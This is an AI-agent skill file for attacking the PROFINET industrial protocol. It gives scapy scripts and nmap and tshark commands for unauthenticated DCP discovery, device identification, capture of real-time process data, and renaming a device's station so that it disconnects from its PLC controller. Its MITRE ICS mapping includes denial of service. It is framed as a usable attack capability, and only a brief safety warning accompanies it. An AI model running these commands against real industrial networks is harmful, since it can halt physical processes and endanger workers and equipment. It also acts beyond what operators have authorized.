---
name: ics-profinet
description: "PROFINET attack skill — DCP discovery, device identification, firmware enumeration, name/IP manipulation, parameter read/write, PNIO-CM abuse."
metadata:
  subdomain: ics-ot
  tags: [profinet, profinet-dcp, profinet-io, siemens, ics, ot, layer2]
  mitre_ics_attack: [T0801, T0802, T0836, T0855, T0814, T0816, T0861]
---

# PROFINET Attack

PROFINET is Siemens' industrial Ethernet protocol, the most used industrial Ethernet standard in Europe. It operates at Layer 2 (PROFINET DCP for discovery) and Layer 3/4 (PROFINET IO for real-time data, PROFINET CBA for component-based automation). DCP (Discovery and Configuration Protocol) has no authentication and allows renaming devices and changing IP addresses.

> **Safety Warning:** Changing a PROFINET device's name or IP disrupts communication with its controller, potentially halting industrial processes. DCP attacks are Layer 2 — no IP routing required, just network adjacency.

## Protocols & Ports
- **PROFINET DCP** — Layer 2 (EtherType 0x8892), no IP, multicast-based
- **PROFINET IO** — UDP 34962-34964 (real-time cyclic data)
- **PROFINET CM** — TCP 34964 (connection management)
- **LLDP** — Layer 2 (EtherType 0x88CC) for topology discovery

## Discovery (DCP — Layer 2)

```bash
# Profi-DCP scanner (requires Layer 2 access)
# Using scapy for DCP Identify All
python3 -I -c '
from scapy.all import *
from scapy.contrib.pnio_dcp import *

# DCP Identify All (multicast)
pkt = Ether(dst="01:0e:cf:00:00:00") / ProfinetDCP(
    service_id=0x05,  # Identify
    service_type=0x00,  # Request
    xid=0x01000001
) / DCPIdentifyReqBlock(option=0xff, sub_option=0xff)

ans, unans = srp(pkt, iface="eth0", timeout=5)
for snd, rcv in ans:
    if ProfinetDCP in rcv:
        print(f"Device: {rcv.src}")
        # Parse DCP response blocks for name, IP, vendor
'

# Nmap PROFINET discovery
nmap --script pn-discovery -e eth0 10.0.0.0/24

# Wireshark/tshark passive capture
tshark -i eth0 -f "ether proto 0x8892" -T fields \
  -e eth.src -e pn_dcp.block_info_station_name \
  -e pn_dcp.block_info_ip_address
```

## Device Identification

```python
# DCP Identify specific device
python3 -I -c '
from scapy.all import *
from scapy.contrib.pnio_dcp import *

# Target specific MAC address
target_mac = "00:0e:cf:xx:xx:xx"

pkt = Ether(dst=target_mac) / ProfinetDCP(
    service_id=0x05,
    service_type=0x00,
    xid=0x01000002
) / DCPIdentifyReqBlock(option=0xff, sub_option=0xff)

ans = srp1(pkt, iface="eth0", timeout=3)
if ans and ProfinetDCP in ans:
    print("Device identified")
    # Parse: station name, IP, subnet, gateway, vendor ID, device ID
'
```

## Name/IP Manipulation (HIGH RISK)

```python
# DCP Set — Change device station name (DISRUPTIVE)
python3 -I -c '
from scapy.all import *
from scapy.contrib.pnio_dcp import *

target_mac = "00:0e:cf:xx:xx:xx"

# Change station name — this BREAKS communication with the PLC controller
pkt = Ether(dst=target_mac) / ProfinetDCP(
    service_id=0x04,  # Set
    service_type=0x00,  # Request
    xid=0x01000003
) / DCPSetReqBlock(
    option=0x02,       # Device properties
    sub_option=0x02,   # Name of Station
    dcp_block_length=len("attacker-device"),
    station_name="attacker-device"
)

# WARNING: Sending this will disconnect the device from its controller
# ans = srp1(pkt, iface="eth0", timeout=3)
'
```

## PNIO Real-Time Data Capture

```bash
# Capture PROFINET IO cyclic data
tshark -i eth0 -f "ether proto 0x8892 or udp port 34962" -c 100

# Analyze PROFINET IO frames
tshark -i eth0 -Y "pn_io" -T fields \
  -e eth.src -e eth.dst -e pn_io.frame_id \
  -e pn_io.data -c 50
```

## MITRE ICS ATT&CK Mapping
- **T0801** — Monitor Process State (IO data capture)
- **T0802** — Automated Collection (DCP enumeration)
- **T0836** — Modify Parameter (DCP Set name/IP)
- **T0855** — Unauthorized Command Message
- **T0814** — Denial of Service (name change disrupts communication)
- **T0816** — Device Restart/Shutdown (via DCP reset)
- **T0861** — Point & Tag Identification (DCP Identify)
